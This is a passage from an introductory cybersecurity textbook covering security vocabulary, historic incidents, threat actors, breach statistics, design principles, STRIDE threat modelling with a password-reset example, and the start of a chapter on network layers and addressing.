# Cybersecurity Foundations: How Attacks and Defenses Work

Dec 23, 2026 · @Mark Gidley

## Preface

This book explains how computer systems are attacked and how they are defended, from first principles, so that every later topic in security has somewhere to stand. It covers the threat landscape, the core principles defenders reason with, networking, cryptography, identity, operating systems, web applications and the cloud, then shows how real attacks unfold, how organisations manage risk, and how to build a career in the field.

### Who it is for

It is written for three readers. Newcomers who are curious about security and want a map before choosing a path. Developers, system administrators and IT staff who already build or run systems and want to understand the threats those systems face. And students preparing for an entry-level certification such as CompTIA Security+ who want the ideas behind the exam objectives, not just the vocabulary. You need no security background. You should be comfortable using a computer, and it helps to have typed a few commands into a terminal and read a short Python script. Chapter 3 teaches all the networking you need.

### Where it sits in the library

This is the first of the security books in this library. It is the foundation the others build on. The companion book on defensive security and incident response goes deep on the blue team: monitoring, detection engineering, security operations centres and handling incidents from first alert to lessons learned. The books on ethical hacking teach offensive testing in authorised labs. Where a topic belongs to one of those books, this one gives you the concept and points you there. Readers coming from the AI books will find Chapter 10 and Chapter 14 touch on how machine learning is changing both attack and defence, and the AI safety and governance book in this library covers the risks of AI systems themselves.

### How the book is organised

| Part | Chapters | What you will be able to do |
| --- | --- | --- |
| I. Thinking about security | 1 to 2 | Describe who attacks and why, and reason about any system with the core principles and a threat model |
| II. The technical foundations | 3 to 8 | Explain how networks, cryptography, identity, operating systems, web applications and cloud platforms work and where each one fails |
| III. Attacks, risk and operations | 9 to 12 | Trace an attack from first step to impact, explain the common attack types, measure and manage risk, and describe how a security team detects and responds |
| IV. Practice and career | 13 to 14 | Secure yourself and a small organisation, and plan a path into the profession |

Read Part I first. Parts II and III build on it and are best read in order, because each technical chapter ends by naming the attacks that target it and Part III gathers those attacks together. Part IV can be read at any point. Each chapter ends with exercises, and Appendix A has a full worked solution to every one.

### How the examples were tested

Every command and program in this book that runs on a single machine was executed while the book was written, on 23 December 2026, in a sandbox running Ubuntu 24.04 with Python 3.13, OpenSSL 3.0, the Python cryptography library 50.0 and argon2-cffi 25.1. Outputs shown in the text are the real outputs from that run, trimmed only where marked with `...`. Values that are random by design, such as keys, salts and nonces, will differ on your machine. Appendix E lists what was run and what was not. Anything that would touch a system the author does not own was not run, and no example in this book needs one.

### Conventions

- `$ command` is something you type in a POSIX shell such as bash. Do not type the `$`.
- Lines without a prompt are output.
- `# comment` explains a line and is ignored by the shell.
- Python listings are complete programs you can save and run with `python3 file.py`.
- **Bold** marks a term when it is first defined. Every bold term is in the glossary in Appendix B.

### A note on law and ethics

Security knowledge cuts both ways. The same understanding that lets you defend a system tells you how it can be broken, so the field runs on one rule above all others: **only test systems you own, or systems whose owner has given you explicit written permission to test.** Scanning, probing or logging in to someone else’s computer without permission is a crime in most countries, under laws such as the US Computer Fraud and Abuse Act and the UK Computer Misuse Act 1990, even if you mean no harm and change nothing. This book explains attacks so that you can recognise and stop them. Its hands-on examples run only against your own machine. Chapter 14 covers the law, authorisation and responsible disclosure in more detail, and Appendix C shows how to build a safe practice lab of your own.

## Chapter 1: What cybersecurity is and the threat landscape

Cybersecurity is the practice of keeping computer systems, the data they hold and the people who rely on them safe from deliberate harm. It is a contest between people: attackers who want something a system protects, and defenders who want to keep it. This chapter introduces the vocabulary the rest of the book uses, the people on the other side, and the numbers that tell us where attacks actually come from.

### 1.1 The six words every security conversation uses

Security has a small core vocabulary. Most confusion in the field comes from mixing these words up, so learn them precisely.

| Term | Meaning | Example |
| --- | --- | --- |
| **Asset** | Anything of value that needs protecting | Customer records, a payment server, a company’s reputation, an employee’s laptop |
| **Threat** | Something that could cause harm to an asset, usually a person with a motive | A criminal group that wants to steal card numbers |
| **Vulnerability** | A weakness that a threat could use | A web form that does not check its input, or a password that is reused |
| **Exploit** | A technique or piece of code that takes advantage of a vulnerability | A crafted request that makes the form leak the database |
| **Risk** | The chance that a threat uses a vulnerability, combined with how bad the result would be | High: the form faces the internet and the database holds 40,000 card numbers |
| **Control** | A measure that reduces risk | Fixing the form, encrypting the data, monitoring for odd queries |

The relationship between them is the heart of the discipline. A threat exploits a vulnerability to harm an asset. Risk measures how likely and how bad that is. Controls reduce risk by removing vulnerabilities, making them harder to exploit, limiting the harm, or noticing quickly when it happens. You cannot remove every vulnerability, and you cannot stop every threat from existing, so security is always about managing risk to an acceptable level rather than reaching perfect safety. Chapter 11 turns this into a formal method.

Two more words come up constantly. A **security incident** is an event that actually harms, or threatens to harm, the confidentiality, integrity or availability of a system or its data. A **data breach** is an incident in which data is confirmed to have been exposed to someone who should not have it. Every breach is an incident; most incidents are not breaches.

### 1.2 A short history in ten incidents

The field’s ideas grew out of real attacks. Each of these incidents taught defenders something that is still true.

| Year | Incident | What happened | The lasting lesson |
| --- | --- | --- | --- |
| 1988 | Morris worm | A self-spreading program written by a graduate student exploited known flaws in Unix services and weak passwords, and slowed or crashed an estimated several thousand of the roughly 60,000 machines then on the internet | Connected systems fail together. The incident led to the first computer emergency response team (CERT) |
| 2000 | ILOVEYOU | An email attachment disguised as a love letter overwrote files and mailed itself to everyone in the victim’s address book | People open attachments. Social engineering beats technical defences |
| 2010 | Stuxnet | Malware built by nation states crossed an air gap on USB drives and sabotaged uranium-enrichment centrifuges in Iran by sending them false commands | Software can cause physical damage, and well-funded attackers will spend years on one target |
| 2017 | WannaCry | Ransomware spread on its own through a Windows file-sharing flaw (SMBv1, the EternalBlue exploit) that had been patched two months earlier, hitting hospitals, factories and railways in about 150 countries | Unpatched systems are a public danger, and patching late is almost as bad as never |
| 2017 | NotPetya | Malware hidden in an update for Ukrainian accounting software destroyed data at companies worldwide, causing damage the US government later estimated at about 10 billion dollars | Attacks aimed at one country spread to everyone. Trusted update channels are a target |
| 2020 | SolarWinds | Attackers broke into a software vendor’s build system and inserted a backdoor into a legitimate update for its network-monitoring product, which about 18,000 customers installed | A supplier’s compromise becomes your compromise. Build pipelines need protecting |
| 2021 | Colonial Pipeline | A ransomware group entered through an old VPN account protected only by a password, and the company shut down the largest fuel pipeline on the US east coast for several days | One forgotten account without multi-factor authentication can stop critical infrastructure |
| 2021 | Log4Shell | A flaw in Log4j, a logging library used inside countless Java applications, let attackers run code just by getting a crafted string written to a log | You are exposed through every component you depend on, including ones you did not know you had |
| 2023 | MOVEit | A criminal group exploited an unknown flaw in a popular file-transfer product and stole data from well over two thousand organisations in a few weeks | Internet-facing software is a target for mass exploitation within days of discovery |
| 2024 | XZ Utils backdoor | Over about two years, a contributor using a false identity gained the trust of a tired volunteer maintainer of a compression library and slipped a backdoor into it. An engineer at Microsoft noticed a half-second delay in SSH logins and caught it just before it reached stable Linux releases | Open-source projects depend on unpaid people who can be manipulated. Curiosity about small anomalies saves the day |

Figures for older incidents are estimates from the time and vary between sources. The pattern matters more than the numbers: attacks moved from curiosity to crime to geopolitics, and from single machines to supply chains that touch thousands of organisations at once.

### 1.3 Who attacks, and why

Defenders who understand their adversaries make better decisions. A small online shop and a defence contractor face very different people, and the right controls differ accordingly. Security teams group adversaries into a handful of types, called **threat actors**.

| Threat actor | Main motive | Typical skill and resources | What they usually do |
| --- | --- | --- | --- |
| Organised cybercriminals | Money | Moderate to high, run like businesses | Ransomware, data theft for extortion or sale, payment fraud, business email compromise |
| Ransomware affiliates | Money | Varies; they rent tools from a ransomware-as-a-service operator | Break in, steal data, encrypt systems, demand payment |
| Initial access brokers | Money | Moderate | Break into networks and sell the access to other criminals |
| Nation-state groups | Espionage, sabotage, influence, sometimes money | Very high, patient, well funded | Long, quiet intrusions to steal secrets or pre-position for disruption; often called advanced persistent threats (APTs) |
| Hacktivists | Ideology or protest | Low to moderate | Website defacement, denial of service, leaking documents |
| Insiders | Money, grievance, coercion, or simple mistakes | Already have access | Data theft, sabotage, or accidental exposure |
| Opportunists (“script kiddies”) | Curiosity, reputation, thrills | Low; use other people’s tools | Scanning the internet for easy, known weaknesses |

Three features of the modern landscape deserve emphasis.

First, cybercrime is an economy with specialists. One group writes the ransomware, another breaks into networks and sells access, another launders the payments, and another runs the negotiations. This **ransomware-as-a-service** model means attackers do not need to be skilled at everything, and it is why ransomware grew so fast.

Second, the line between crime and state activity is blurred. Some governments tolerate or direct criminal groups, and some state groups steal money.

Third, most attacks are not personal. Opportunists and criminals scan the whole internet for any machine with a known weakness, then decide later whether the victim is worth their time. A small business is not too small to be attacked; it is simply attacked by software that does not care who it is.

### 1.4 The attack surface

The **attack surface** is the sum of all the points where an attacker could try to get in or get data out. It has three layers.

- **Digital**: every internet-facing server, web application, API, VPN, email account, cloud service and remote-access tool, plus all the software components inside them.
- **Human**: every person who can be tricked into clicking, typing a password, approving a login or sending money.
- **Physical**: offices, data centres, laptops, phones, USB ports and paper.

The attack surface has grown enormously in the last fifteen years. Cloud services moved data outside the office walls. Remote work put company laptops on home networks. Phones carry the same email and chat as desktops. Internet-of-things devices such as cameras and smart thermostats added computers that are rarely updated. And modern software is assembled from hundreds of open-source packages, each one a potential way in. A large part of practical security is simply knowing what you have, which is why asset inventory is the first category in nearly every framework you will meet in Chapter 11.

### 1.5 Where attacks come from: the numbers

Two annual reports are the most cited sources on real breaches, and both are worth reading in full each year.

The **Verizon Data Breach Investigations Report (DBIR)** analyses tens of thousands of incidents contributed by law enforcement, forensic firms and insurers. Its 2026 edition, published in May 2026 and covering incidents from November 2024 to October 2025, found that for the first time in the report’s 19 years, exploiting software vulnerabilities had overtaken stolen credentials as the most common way attackers got in ([Verizon 2026 DBIR](https://www.verizon.com/business/resources/reports/dbir/)).

| Initial access vector (2026 DBIR, known vectors in breaches) | Share |
| --- | --- |
| Exploitation of vulnerabilities | 31% |
| Phishing | 16% |
| Credential abuse (stolen or guessed passwords) | 13% |
| Pretexting (an invented story, often to trigger a payment) | 6% |

The same report found that ransomware was involved in 48% of breaches, while ransom payments were shrinking and more victims were refusing to pay. It also reported that people clicked malicious links on mobile devices noticeably more often than in email, pushing attackers towards texts and phone calls ([Verizon 2026 DBIR](https://www.verizon.com/business/resources/reports/dbir/); [executive summary](https://www.verizon.com/business/resources/executivebriefs/2026-dbir-executive-summary.pdf)).

The **IBM Cost of a Data Breach Report**, researched by the Ponemon Institute, measures what breaches cost. Its 2026 edition, based on 602 organisations breached between March 2025 and February 2026, put the global average cost of a breach at 4.99 million US dollars, the highest in the study’s history, and the US average at 11.5 million. One in four malicious breaches involved AI-enabled techniques such as deepfake impersonation, and those cost about 6 million dollars on average. Only 37% of breached organisations encrypted sensitive data both at rest and in transit ([IBM newsroom, 29 July 2026](https://newsroom.ibm.com/2026-07-29-ibm-study-one-in-four-malicious-breaches-are-ai-enabled,-costing-companies-6-million-on-average)).

Read such statistics carefully. Each report counts different things from different samples, and percentages describe the incidents that were detected and reported, not all attacks. Still, the broad message has been stable for years: most breaches start with an unpatched system, a phished person or a stolen password, and the basics covered in Part II stop most of them.

### 1.6 Why defence is hard, and why it is winnable

People often describe security as an unfair fight. The attacker needs to find one way in; the defender must close them all. Systems are complex, staff are busy, budgets are limited, and software ships with bugs. All of this is true.

But defenders have advantages too, and good security uses them.

- **Home ground.** Defenders know their own network. An attacker inside it must move through unfamiliar territory, and every step is a chance to be noticed. This is the idea behind detection, covered briefly in Chapter 12 and in depth in the companion book on defensive security.
- **The attacker must succeed many times.** A real intrusion is a chain of steps: get in, stay in, find the valuable data, get it out. Breaking any link stops the attack. Chapter 9 shows this chain in detail.
- **Most attacks are cheap and generic.** Opportunistic attackers move on to easier targets when they meet resistance. Patching, multi-factor authentication and backups defeat most of them.
- **Defenders can prepare.** Attackers improvise; defenders can rehearse.

### 1.7 AI and the threat landscape

AI has become part of both sides of security. Attackers use generative models to write convincing phishing messages in any language, to clone voices and faces for fraud, to speed up finding and exploiting vulnerabilities, and to write malware faster. The 2026 DBIR reported generative AI assisting 15 different attack techniques, and IBM’s 2026 study found AI-enabled breaches had grown 56% in a year. Defenders use the same technology to triage alerts, spot unusual behaviour, review code for flaws and fix vulnerabilities faster.

The principles in this book do not change because of AI. A deepfake voice asking for an urgent payment is still pretexting, and the defence is still a verification process that does not rely on recognising a voice. A vulnerability found by an AI model is still patched the same way. What AI changes is speed: the time between a weakness becoming known and attackers exploiting it at scale keeps shrinking, which makes fast patching and good fundamentals more important, not less.

### 1.8 Worked example: the threat landscape of a small online bakery

Apply the vocabulary to a concrete case. Rosa runs a bakery with eight staff. It sells cakes through a website built on a popular hosted e-commerce platform, takes card payments through the platform’s payment processor, keeps a customer mailing list of 6,000 addresses, and runs its accounts on a cloud accounting service. Staff share two office laptops and use their own phones for email.

**Step 1: list the assets.** The website and its ability to take orders (availability matters most in the run-up to holidays). The customer list (names, emails, addresses, order history). Card payments (handled by the processor, so the bakery never stores card numbers, which is good). The accounts and bank login. The email accounts, because email resets every other password. The laptops. The bakery’s reputation.

**Step 2: name the likely threat actors.** Opportunistic criminals who phish small businesses for email and bank logins. Fraudsters who send fake supplier invoices or impersonate Rosa to ask staff for payments. Ransomware affiliates who encrypt any computer they can reach. A disgruntled former employee who still knows the shared password. Nation-state groups are not a realistic threat here.

**Step 3: find the vulnerabilities.** The two laptops share one account and the password is written on a sticky note. Email accounts have no multi-factor authentication. The former employee who left last month still has a login to the e-commerce platform. Nobody checks whether the laptops have installed their updates. There is no backup of the recipes and order spreadsheets beyond the laptops themselves.

**Step 4: judge the risk.** The highest risks are a phished email account (likely, and it unlocks everything else), payment fraud through a fake invoice (likely, and money sent is hard to recover), and ransomware wiping the only copy of business files (less likely, but very damaging).

**Step 5: choose controls.** Turn on multi-factor authentication for email, the e-commerce platform, the accounting service and the bank. Remove the former employee’s access and give every person their own login. Turn on automatic updates. Back up business files to a cloud service with version history. Agree a rule that any change to supplier bank details is confirmed by phoning a number already on file. Total cost: a few hours and almost no money.

This five-step reasoning is a simple form of threat modelling, and Chapter 2 makes it systematic. Notice that none of the controls is exotic. Most real risk reduction comes from doing ordinary things consistently.

### Exercises

1. For each statement, name the term from Section 1.1 it describes: (a) a laptop running a version of a web browser with a known flaw; (b) a criminal group targeting accounting firms; (c) installing the browser update; (d) the tax records stored on the laptop; (e) a web page crafted to take over that browser version.
2. Explain the difference between a security incident and a data breach, and give one example of an incident that is not a breach.
3. Choose two incidents from the table in Section 1.2 and explain which threat actor type was responsible and what single control might have prevented or limited each one.
4. A friend says, “My business is too small for hackers to bother with.” Using Section 1.3, write a three-sentence reply.
5. List at least eight elements of the attack surface of a typical secondary school, divided into digital, human and physical.
6. The 2026 DBIR found vulnerability exploitation overtook credential abuse as the top initial access vector. Suggest two reasons this might have happened and one caution about reading too much into a single year’s figure.
7. Repeat the five steps of Section 1.8 for a dental practice with three dentists, a receptionist, a booking website and patient records in a cloud practice-management system. Identify the single most important control.

### Key takeaways

- Threats exploit vulnerabilities to harm assets; risk measures likelihood and impact; controls reduce risk. Perfect security does not exist, so the goal is acceptable risk.
- Attackers range from opportunists to nation states. Most attacks are automated and impersonal, so no organisation is too small to be hit.
- The attack surface spans systems, people and places, and it has grown with cloud, remote work and software supply chains.
- Breach data consistently shows unpatched software, phishing and stolen passwords as the main ways in. Fundamentals stop most attacks.
- Defenders have real advantages: home ground, attack chains that can be broken at any link, and time to prepare.

## Chapter 2: Core principles and threat modelling

A handful of principles let you reason about the security of any system, from a door lock to a cloud platform, without memorising every product and attack. This chapter teaches those principles and then the most practical skill in the field: threat modelling, a structured way of asking what could go wrong before an attacker shows you.

### 2.1 The CIA triad

Almost every security goal is one of three properties, together called the **CIA triad**.

- **Confidentiality**: information is seen only by those allowed to see it. A leaked medical record, an eavesdropped Wi-Fi session and a misconfigured public cloud bucket are confidentiality failures.
- **Integrity**: information and systems are changed only in authorised ways, and changes can be detected. A tampered bank transfer, a defaced website and malware inserted into a software update are integrity failures.
- **Availability**: systems and information are there when authorised people need them. A website knocked offline by a flood of traffic, a hospital locked out of its records by ransomware and a data centre without power are availability failures.

The three often pull against each other, and the right balance depends on the asset. A hospital’s patient records need high confidentiality, but availability matters even more in an emergency: a doctor who cannot see an allergy is a greater danger than one too many people seeing it. A public weather website needs no confidentiality at all, but its integrity matters (nobody should change the forecast) and so does its availability. A good habit is to ask, for every asset, which of the three would hurt most to lose.

Ransomware is a useful case to classify. Encrypting a victim’s files attacks availability. Modern ransomware groups also steal the data first and threaten to publish it, which attacks confidentiality too. That is why backups alone no longer remove the pressure to pay.

### 2.2 Beyond the triad

Three further properties come up often enough to name.

| Property | Meaning | Typical mechanism |
| --- | --- | --- |
| **Authenticity** | You can trust who or what a message or person really is | Digital signatures, certificates, strong authentication |
| **Non-repudiation** | Someone cannot credibly deny having done something | Digital signatures with keys only they hold, tamper-evident logs |
| **Privacy** | Personal information is collected and used only in ways the person would expect and the law allows | Data minimisation, consent, access controls, retention limits |

Privacy and confidentiality overlap but are not the same. A company can keep your data perfectly confidential from outsiders and still violate your privacy by using it for purposes you never agreed to. Chapter 11 covers the privacy laws that make this a legal question as well as an ethical one.

### 2.3 Identification, authentication, authorisation and accounting

Whenever a system decides whether to let someone do something, four separate questions are being answered. Mixing them up causes real vulnerabilities, so keep them apart.

| Step | Question | Example |
| --- | --- | --- |
| **Identification** | Who do you claim to be? | Typing the username `rosa` |
| **Authentication** | Can you prove it? | Entering the right password and approving a prompt on your phone |
| **Authorisation** | What are you allowed to do? | Rosa may edit products but not see payroll |
| **Accounting** (auditing) | What did you do? | A log entry: `rosa changed price of item 112 at 09:14` |

The last three are often shortened to AAA. Many serious web vulnerabilities, including the one at the top of the OWASP Top 10, are authorisation failures in systems with perfectly good authentication: the application checks that you are logged in, but not that the record you asked for is yours. Chapter 5 covers authentication and authorisation in depth, and Chapter 7 shows how they fail in web applications.

### 2.4 Principles of secure design

In 1975 Jerome Saltzer and Michael Schroeder published a list of design principles for protecting information in computer systems. Half a century later they remain the best short guide to building secure systems. The most important ones, in modern language:

- **Least privilege.** Every user, program and process should have only the access it needs to do its job, and only for as long as it needs it. A web server does not need administrator rights. A marketing intern does not need the finance share. When something is compromised, least privilege limits how far the damage spreads.
- **Fail-safe defaults.** Deny by default, and grant access explicitly. A firewall that blocks everything except listed services fails safe. One that allows everything except listed threats fails open.
- **Complete mediation.** Check every access, every time, not just the first. A system that checks permissions when you open a file but not when you write to it later can be abused if your permissions change in between.
- **Economy of mechanism.** Keep security mechanisms small and simple, because complex code hides bugs and is hard to review.
- **Open design.** Security should not depend on the attacker not knowing how the system works. This echoes **Kerckhoffs’s principle** from 1883 cryptography: a cipher should stay secure even if everything about it except the key is public. Security that relies on secrecy of the design is called security through obscurity, and it fails as soon as the design leaks.
- **Separation of privilege.** Require more than one condition, or more than one person, for sensitive actions. Two keys to open a vault; two people to approve a large payment; a password plus a phone to log in.
- **Least common mechanism.** Minimise shared resources between users, because anything shared is a path for leaks or interference.
- **Psychological acceptability.** Security that is too hard to use will be bypassed. If the secure way is not also the easy way, people will find an insecure shortcut.

Two later principles complete the set. **Secure by default** means a product ships in its safe configuration and the customer must deliberately weaken it, rather than ship open and expect the customer to harden it. **Secure by design** means security is considered from the first sketch of a system rather than added at the end, when changes are expensive. Both have become explicit goals of government guidance, such as the US Cybersecurity and Infrastructure Security Agency’s Secure by Design initiative.

### 2.5 Defence in depth and types of control

No single control is perfect, so good security layers several, arranged so that an attacker who defeats one meets another. This is **defence in depth**. A castle had a moat, walls, a gatehouse, guards and a keep; a modern network has email filtering, patched systems, multi-factor authentication, endpoint protection, network segmentation, monitoring and backups. An attacker who phishes one password still faces the second factor; one who gets past that lands on a segmented network where the valuable servers are unreachable; one who reaches them anyway trips an alert; and if everything else fails, backups let the organisation recover.

Controls can be classified two ways: by what they do, and by what kind of thing they are.

| Function | Purpose | Technical example | Administrative example | Physical example |
| --- | --- | --- | --- | --- |
| Preventive | Stop an incident happening | Firewall rules, multi-factor authentication | Background checks before hiring | Locked server room |
| Detective | Notice that something is happening or has happened | Intrusion detection, log alerts | Regular access reviews | CCTV, door alarms |
| Corrective | Limit damage and restore normal operation | Restoring from backup, isolating an infected host | Incident response plan | Fire suppression |
| Deterrent | Discourage an attacker from trying | Login warning banners | Disciplinary policy | Visible guards, signs |
| Compensating | Provide equivalent protection when the preferred control is not possible | Extra monitoring on a legacy system that cannot be patched | Manual review of a process that cannot be automated | An escorted visitor policy where badges cannot be issued |

A balanced security programme has controls in each function. Organisations that invest only in prevention are blind when prevention fails, which it eventually will.

### 2.6 Zero trust

Traditional networks were built like castles: a strong perimeter firewall, and anything inside trusted by default. That model broke down as staff worked from home, data moved to the cloud and attackers learned to get inside by phishing one employee. Once inside a flat, trusting network, an attacker could reach almost everything.

**Zero trust** replaces location-based trust with continuous verification. NIST Special Publication 800-207, published in 2020, describes its core ideas:

- No implicit trust based on network location. Being on the office network grants nothing on its own.
- Every request to a resource is authenticated and authorised, using the identity of the user, the health of their device and the context of the request.
- Access is granted per session and with least privilege, to a specific resource rather than to a whole network.
- Everything is monitored, and policy adapts to what is observed.

Zero trust is an architecture and a direction of travel, not a product you can buy in one box, despite vendor marketing. In practice it means strong identity (Chapter 5), healthy managed devices (Chapter 6), fine-grained access to applications instead of broad network access, and good logging.

### 2.7 Security, usability and cost

Security is never the only goal. Every control costs money, time or convenience, and the people who bear those costs will push back if the benefit is not clear. A password policy demanding 20 random characters changed monthly produces passwords written on sticky notes. A firewall so strict that developers cannot work produces unofficial cloud accounts that nobody secures, a problem called **shadow IT**.

Good security professionals think like engineers and economists: they ask what risk a control reduces, what it costs, and whether a cheaper or easier control would do nearly as well. The best controls are nearly invisible. Password managers and passkeys (Chapter 5) improve security and convenience at the same time, which is why they spread.

### 2.8 Threat modelling

**Threat modelling** is the practice of systematically identifying what could go wrong with a system, so that defences can be designed in rather than bolted on after an incident. It can be done on a whiteboard in an hour for a single feature, or over weeks for a large platform. Adam Shostack, who led threat modelling at Microsoft, reduced it to four questions that are now widely used, including in the industry’s Threat Modeling Manifesto:

1. What are we working on?
2. What can go wrong?
3. What are we going to do about it?
4. Did we do a good enough job?

#### Question 1: model the system

Draw how the system works. The most common format is a **data-flow diagram** with four kinds of element: external entities (users, other systems), processes (code that runs), data stores (databases, files) and data flows (arrows between them). Then draw **trust boundaries**: lines where data passes between areas with different levels of trust, such as from the internet to your web server, or from your application to a third-party API. Most vulnerabilities live where data crosses a trust boundary, because that is where an attacker’s input meets your code.

#### Question 2: find threats with STRIDE

Staring at a diagram and asking “what could go wrong?” works poorly. A checklist helps. The most popular is **STRIDE**, developed at Microsoft in 1999. Each letter is a category of threat, and each is the opposite of a security property.

| Letter | Threat | Property violated | Example | Typical mitigation |
| --- | --- | --- | --- | --- |
| S | Spoofing | Authenticity | Logging in as another user with a stolen password | Strong authentication, multi-factor |
| T | Tampering | Integrity | Changing the price field in a web request | Server-side validation, signatures, access control |
| R | Repudiation | Non-repudiation | A user denies placing an order and there is no reliable record | Secure, tamper-evident logging |
| I | Information disclosure | Confidentiality | An error message reveals database details | Encryption, access control, generic error messages |
| D | Denial of service | Availability | Flooding the login page with requests | Rate limiting, capacity, upstream protection |
| E | Elevation of privilege | Authorisation | A normal user reaches the admin panel | Authorisation checks on every request, least privilege |

Walk every element and every flow crossing a trust boundary, and ask the six STRIDE questions of each. You will produce a long list, much of it obvious. That is the point: the obvious threats are the ones teams forget.

Other methods suit other needs. **Attack trees**, popularised by Bruce Schneier, put an attacker’s goal at the root and break it into the alternative ways of achieving it, which is good for analysing one high-value goal in depth. **PASTA** (Process for Attack Simulation and Threat Analysis) is a seven-stage, risk-centred method aimed at business impact. **LINDDUN** does for privacy what STRIDE does for security.

#### Question 3: decide what to do

For each threat there are four possible responses, the same four used in risk management generally (Chapter 11):

- **Mitigate**: add a control that reduces the risk.
- **Eliminate**: remove the feature or data that creates the risk. Data you never collect cannot leak.
- **Transfer**: make someone else carry the risk, for example by using a payment processor so you never touch card numbers, or by buying insurance.
- **Accept**: decide consciously that the risk is low enough to live with, and record that decision.

#### Question 4: check your work

Review the model with someone who did not build the system. Confirm each mitigation was actually built and tested. Revisit the model when the design changes. A threat model is a living document, not a box ticked once.

### 2.9 Worked example: threat modelling a password-reset feature

Password reset is a classic source of account takeovers, which makes it a good first model. The design: a user who has forgotten their password enters their email address on a web form. The server generates a reset link containing a token, emails it, and the user clicks the link and chooses a new password.

**What are we working on?** The elements are: the user (external entity), the web application (process), the user database (data store), the email service (external entity), and flows for the reset request, the emailed link, and the new password submission. There are trust boundaries between the browser and the application, and between the application and the external email service. The user’s email inbox is also outside our control.

**What can go wrong?** Applying STRIDE to each flow gives a list like this.

| STRIDE | Threat | Mitigation |
| --- | --- | --- |
| Spoofing | Attacker guesses or predicts a reset token and resets someone else’s password | Generate tokens with a cryptographically secure random generator, at least 128 bits; never derive them from the time or user ID |
| Spoofing | Attacker who has taken over the victim’s email account resets every other password | Offer multi-factor authentication that is still required after a reset; notify the user through another channel |
| Tampering | Attacker changes the user ID in the final password-change request to reset a different account | Tie the token to one account on the server; ignore any user ID sent by the browser |
| Repudiation | Victim’s password changes and nobody can tell how | Log reset requests and completions with time, source address and account |
| Information disclosure | The form says “no account with that email”, letting attackers test which emails are registered | Give the same response whether or not the account exists |
| Information disclosure | Token leaks through browser history, server logs or the `Referer` header sent to third-party scripts on the reset page | Single-use tokens that expire in about 15 to 60 minutes; no third-party scripts on the reset page; avoid logging full URLs |
| Denial of service | Attacker floods a victim’s inbox, or the email service, with reset emails | Rate-limit requests per account and per source address |
| Elevation of privilege | Reset works for administrator accounts with the same weak process | Require stronger checks, or a separate process, for privileged accounts |

**What will we do about it?** Every mitigation in the table is cheap to build if planned from the start, and expensive to retrofit after a breach. The team decides to mitigate all of them, and to accept the residual risk that a user whose email is compromised and who has no second factor can still lose their account, while encouraging second factors.

**Did we do a good job?** A colleague reviews the model and spots a missing threat: the new password is not checked against lists of known breached passwords. It is added. Tests are written for token expiry, single use and the identical responses.

This took perhaps an hour. It found nine problems before a line of code was written. That ratio of effort to value is why threat modelling is one of the most recommended practices in secure development.

### Exercises

1. Classify each of these as mainly a confidentiality, integrity or availability failure, and explain any that involve more than one: (a) a student changes their grade in a school system; (b) a power cut takes down an online shop; (c) a laptop with unencrypted payroll data is stolen; (d) ransomware encrypts files and the group leaks some of them.
2. For a hospital’s patient-records system and for a public train timetable website, rank confidentiality, integrity and availability in order of importance and justify your ranking.
3. A web application checks that a user is logged in before showing any invoice, and fetches the invoice whose number appears in the URL. Which of the AAA steps is missing, and what could an attacker do?
4. Give an everyday, non-computer example of each of these principles: least privilege, separation of privilege, fail-safe defaults and defence in depth.
5. Classify each control by function and type (from the table in Section 2.5): (a) quarterly review of who has access to the finance system; (b) full-disk encryption on laptops; (c) a badge reader on the office door; (d) restoring a deleted file from last night’s backup; (e) a sign saying the car park is monitored.
6. Explain in your own words why a flat network with a strong perimeter firewall is risky, and what zero trust changes.
7. Draw a simple data-flow diagram for a mobile app that lets users upload a profile photo, which is stored in cloud storage and shown to other users. Mark the trust boundaries, then list at least one threat for each STRIDE category.

### Key takeaways

- Confidentiality, integrity and availability describe almost every security goal; the right balance depends on the asset.
- Identification, authentication, authorisation and accounting are separate questions. Many serious bugs come from checking one and forgetting another.
- Saltzer and Schroeder’s principles, especially least privilege, fail-safe defaults and complete mediation, still guide secure design.
- Layer preventive, detective and corrective controls, because every single control will eventually fail.
- Zero trust removes trust based on network location and verifies every request.
- Threat modelling with four questions and STRIDE finds most design flaws cheaply, before an attacker does.

## Chapter 3: Networking for security

Almost every attack travels over a network, and almost every defence watches or controls one. You do not need to be a network engineer to work in security, but you do need a working model of how data moves from one computer to another, where it can be read or changed on the way, and where defenders can intervene. This chapter builds that model.

### 3.1 Layers: how network communication is organised

Network communication is divided into layers, each solving one problem and relying on the layer below. Two models describe the layers. The seven-layer **OSI model** is a teaching and vocabulary tool; the four-layer **TCP/IP model** is what the internet actually runs on. Security people use both, and “a layer 7 attack” or “a layer 2 problem” refers to the OSI numbers.

| OSI layer | TCP/IP layer | What it does | Examples | Attacks that live here |
| --- | --- | --- | --- | --- |
| 7 Application | Application | The program’s own conversation | HTTP, DNS, SMTP, SSH | Injection, phishing pages, application-level denial of service |
| 6 Presentation | Application | Encoding, encryption, compression | TLS (often placed here), character sets | Downgrade attacks, weak ciphers |
| 5 Session | Application | Managing a conversation over time | Session cookies, RPC sessions | Session hijacking |
| 4 Transport | Transport | Delivering data between programs, identified by port numbers | TCP, UDP | SYN floods, port scanning |
| 3 Network | Internet | Routing packets between networks, by IP address | IPv4, IPv6, ICMP | IP spoofing, route hijacking |
| 2 Data link | Link | Moving frames on one local network, by MAC address | Ethernet, Wi-Fi | ARP spoofing, MAC flooding, rogue access points |
| 1 Physical | Link | Signals on a wire, fibre or radio | Cables, radio | Wiretapping, jamming, cable cutting |

When your browser sends a request, each layer wraps the data from the layer above in its own header, a process called **encapsulation**. The HTTP request is placed inside a TCP segment, which goes inside an IP packet, which goes inside an Ethernet or Wi-Fi frame. Each device along the way reads only the layers it needs: a switch reads the frame, a router reads the packet, and the web server unwraps everything.

The security consequence is important. Anyone positioned on the path can read every layer that is not encrypted. Encryption at a given layer protects everything above it.

### 3.2 Addresses: MAC, IP and CIDR

Two kinds of address matter most.

A **MAC address** is a 48-bit hardware identifier for a network interface, written like `3c:22:fb:91:0a:7e`. It is used only on the local network segment and is easily changed in software, so it is not a reliable identity.

An **IP address** identifies a host on a network and is used for routing across the internet. IPv4 addresses are 32 bits, written as four numbers such as `192.168.10.25`. Because there are only about 4.3 billion of them, three ranges were reserved by RFC 1918 for private networks, which are not routed on the public internet: `10.0.0.0/8`, `172.16.0.0/12` and `192.168.0.0/16`. Home and office networks use these, and a router performs **network address translation (NAT)** to share one public address. IPv6 addresses are 128 bits, written in hexadecimal such as `2001:db8::25`, and there are enough for every device to have a public address. Security teams must remember that IPv6 is often enabled by default on modern systems even where nobody configured it, and firewall rules written only for IPv4 leave it open.

